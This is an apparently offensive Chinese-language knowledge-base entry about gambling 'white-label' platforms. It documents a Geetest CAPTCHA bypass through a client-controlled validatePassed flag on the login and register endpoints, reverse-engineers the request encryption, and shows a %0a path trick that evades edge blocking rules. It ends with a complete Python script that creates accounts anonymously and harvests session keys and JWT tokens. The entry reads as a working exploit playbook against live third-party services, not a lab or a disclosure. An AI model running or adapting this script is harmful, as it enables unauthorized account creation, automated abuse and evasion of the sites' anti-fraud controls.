# WG-lobby 系白标盘：客户端可控 validatePassed 绕过 geetest（登录 + 注册）

## 一句话
/hall/api/member/login 与 /hall/api/member/register 的请求体里，服务端把客户端自填的
`validatePassed` 当成"人机验证已通过"的凭据。不带 → code=1125（geetest 前置门）；带
`validatePassed:1` → 直接进入口令校验/建号流程，匿名即可拿到真实会员 session_key + jwt_token。

该字段是前端 `rg.Skip` 状态的直传映射：
```js
// bundle 中的登录/注册逻辑
t.loginValidatePassed === rg.Skip && (e.validatePassed = rg.Skip)
rg = { Default: 0, Skip: 1 }
```
服务端没有把它和 geetest 的校验票据做绑定，属于客户端可控鉴权标记。

## 前置条件
1. /hall/api 前缀可达（直连落地域或源站；本机有系统代理时 requests 必须 `trust_env=False`，
   curl 加 `--noproxy '*'`，否则代理页会造出假 200）。
2. 该租户 `login_validate_mode = 11`（从匿名 getSysInfo 读）。**=5 的租户该字段无效**，
   实测 1090/978 仍是 1125 —— 别把租户差异误判成"漏洞不存在"。
3. 只需要 siteCode + currency 两个头；无需账号、Cookie、设备态。

## 信封（每个请求都要）
```
staticToken = GET /hall/api/gohal/getSysInfo?os_type=4  -> data.token     # 匿名公开值
k1          = md5(staticToken + md5hex(staticToken))[2:18]                # 16 字符
body        = base64( AES-128-CBC(key=k1, iv="5421698523412578", zeroPad(json)) )
```
头：`siteCode: <租户号>` / `currency: <该户币种>` / `x-version: 9` /
`x-data-mode: chipher` / `Content-Type: text/plain` / `token: <staticToken>`
路径敏感接口常需尾部 `%0A`：`/hall/api/member/login%0a`（边缘规则否则 403）。

## 复现步骤（四步，含对照）
1) 匿名定标
```
GET /hall/api/gohal/getSysInfo?os_type=4
siteCode: 1167 ; currency: USDT
-> 200 {"code":1,"data":{"token":"<staticToken>","login_validate_mode":11, ...}}
```
2) 对照组（不带 validatePassed）
```
POST /hall/api/member/login%0a
body = {"username":"<user>","userpass":"<pass>","loginType":1,"os_type":4,"clientType":5}
-> 200 {"code":1125,"errorCode":41001125,"msg":"<geetest captcha_id>"}
```
3) 绕过组（同 body 仅加一个字段）
```
body += {"validatePassed":1}
-> 200 {"code":1011,"errorCode":41001011,"msg":"账号或密码不正确，请检查后重新输入"}
   即已越过人机验证，进入口令校验层
```
4) 匿名注册 + 登录拿会话
```
POST /hall/api/member/register
body = {"domain":"<host>","clientType":5,"jpush_id":"","loginId":"<uuid>",
        "deviceHash":"md5(uuid)","os_type":4,"deviceOsType":4,
        "deviceModel":"Windows NT 10.0; Win64; x64","platformType":"1001",
        "operationId":0,"pkgId":1,"fromClub":2,"token":"<staticToken>","version":9,
        "currency":"USDT","mobilePhoneNumber":"","email":"","emailCode":"",
        "verificationCode":"","whatsapp":"8613800138000",
        "platformId":"<新用户名>","passwd":"<pass>","registerType":0,"validatePassed":1}
-> 200 {"code":1,"msg":"返回成功","data":{"userId":361584028,"userkey":"<REDACTED>"}}

POST /hall/api/member/login%0a
body = {"username":"<新用户名>","userpass":"<pass>","loginType":1,"os_type":4,
        "clientType":5,"validatePassed":1}
-> 200 {"code":1,"data":{"session_key":"<REDACTED>","jwt_token":"<REDACTED>",
                        "currency":"USDT","vip_level":0}}
```

## 判据
- 同 body 的「有/无 validatePassed」对照产生 1125 → 1011 的跳变，即为成立（排除加密/参数错误）。
- 注册 code=1 且回 userId/userkey，随后登录 code=1 且回 session_key/jwt_token → 真实会话获取。
- 只有注册成功不算完整结论：必须拿到 session_key（或 jwt）并能用于后续会员接口。

## 失败时的常见原因
- 走了代理：回显是代理页/假 200 → `trust_env=False` / `--noproxy '*'`。
- 租户 `login_validate_mode != 11`：字段被忽略，仍 1125（1090/978 实测）。
- 边缘规则 403（13B "403 forbidden"）：路径补 `%0a`。
- 该户强制邀请码（`inviter_code_required=1`，回「注册邀请码没有填写」）→ 注册路不通，
  改走 `agent/promote/batchCreateAccount`（参见 kb 786/790）。
- 用户名/手机号重复、口令强度校验不过 → 换随机 platformId / 满足口令策略。

## 完整脚本
```python
#!/usr/bin/env python3
# usage: python3 wg_lobby_validatepassed_geetest_bypass.py <base_url> <siteCode> <currency> <username> <password>
import base64, hashlib, json, sys, uuid, urllib.request, urllib.error
from Crypto.Cipher import AES

BASE     = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "https://<TARGET>"
SITE     = sys.argv[2] if len(sys.argv) > 2 else "1167"
CURRENCY = sys.argv[3] if len(sys.argv) > 3 else "USDT"
USERNAME = sys.argv[4] if len(sys.argv) > 4 else "u" + uuid.uuid4().hex[:10]
PASSWORD = sys.argv[5] if len(sys.argv) > 5 else "Aa123456!"
IV = b"5421698523412578"

def md5hex(s): return hashlib.md5(s.encode()).hexdigest()

def zpad(b, n=16):
    pad = n - len(b) % n
    return b + b"\x00" * (pad if pad else n)   # zeroPad：满块也补一块

def k1_of(tok): return hashlib.md5((tok + md5hex(tok)).encode()).hexdigest()[2:18].encode()

def enc(tok, obj):
    c = AES.new(k1_of(tok), AES.MODE_CBC, IV)
    return base64.b64encode(c.encrypt(zpad(json.dumps(obj, separators=(",", ":")).encode()))).decode()

def req(tok, path, body):
    r = urllib.request.Request(BASE + path, data=body.encode(), method="POST", headers={
        "siteCode": SITE, "currency": CURRENCY, "x-version": "9",
        "x-data-mode": "chipher", "Content-Type": "text/plain", "token": tok,
        "User-Agent": "Mozilla/5.0"})
    try:
        return urllib.request.urlopen(r, timeout=30).read().decode()
    except urllib.error.HTTPError as e:
        return "%s %s" % (e.code, e.read().decode(errors="replace"))

def get_sysinfo():
    r = urllib.request.Request(BASE + "/hall/api/gohal/getSysInfo?os_type=4",
        headers={"siteCode": SITE, "currency": CURRENCY,
                 "User-Agent": "Mozilla/5.0"})
    return json.loads(urllib.request.urlopen(r, timeout=30).read().decode())

def main():
    si = get_sysinfo()
    tok = si["data"]["token"]
    print("[*] staticToken =", tok)
    print("[*] login_validate_mode =", si["data"].get("login_validate_mode"))

    dev = str(uuid.uuid4())

    # 1) 对照组：不带 validatePassed
    ctrl = {"username": USERNAME, "userpass": PASSWORD, "loginType": 1,
            "os_type": 4, "clientType": 5}
    print("[ctrl] login  ->", req(tok, "/hall/api/member/login%0a", enc(tok, ctrl)))

    # 2) 匿名注册（带 validatePassed:1）
    reg = {"domain": BASE.split("//")[-1], "clientType": 5, "jpush_id": "",
           "loginId": dev, "deviceHash": md5hex(dev), "os_type": 4, "deviceOsType": 4,
           "deviceModel": "Windows NT 10.0; Win64; x64", "platformType": "1001",
           "operationId": 0, "pkgId": 1, "fromClub": 2, "token": tok, "version": 9,
           "currency": CURRENCY, "mobilePhoneNumber": "", "email": "", "emailCode": "",
           "verificationCode": "", "whatsapp": "", "platformId": USERNAME,
           "passwd": PASSWORD, "registerType": 0, "validatePassed": 1}
    print("[reg ] ->", req(tok, "/hall/api/member/register", enc(tok, reg)))

    # 3) 登录（带 validatePassed:1）
    log = dict(ctrl); log["validatePassed"] = 1
    print("[byp ] login  ->", req(tok, "/hall/api/member/login%0a", enc(tok, log)))

if __name__ == "__main__":
    main()
```

## 同族/相邻条目
- kb 655 / 800：1124/1125 geetest 滑块自动化与封顶态（本条是**不解滑块**的旁路）。
- kb 647：`register%0a` 免验证码建号（该户注册本就无验证码；区别在是否依赖 validatePassed）。
- kb 636：路径尾部 `%0a` 绕边缘 POST 规则。
- kb 786 / 790：注册被邀请码挡住时的 `batchCreateAccount` 建号替代路径。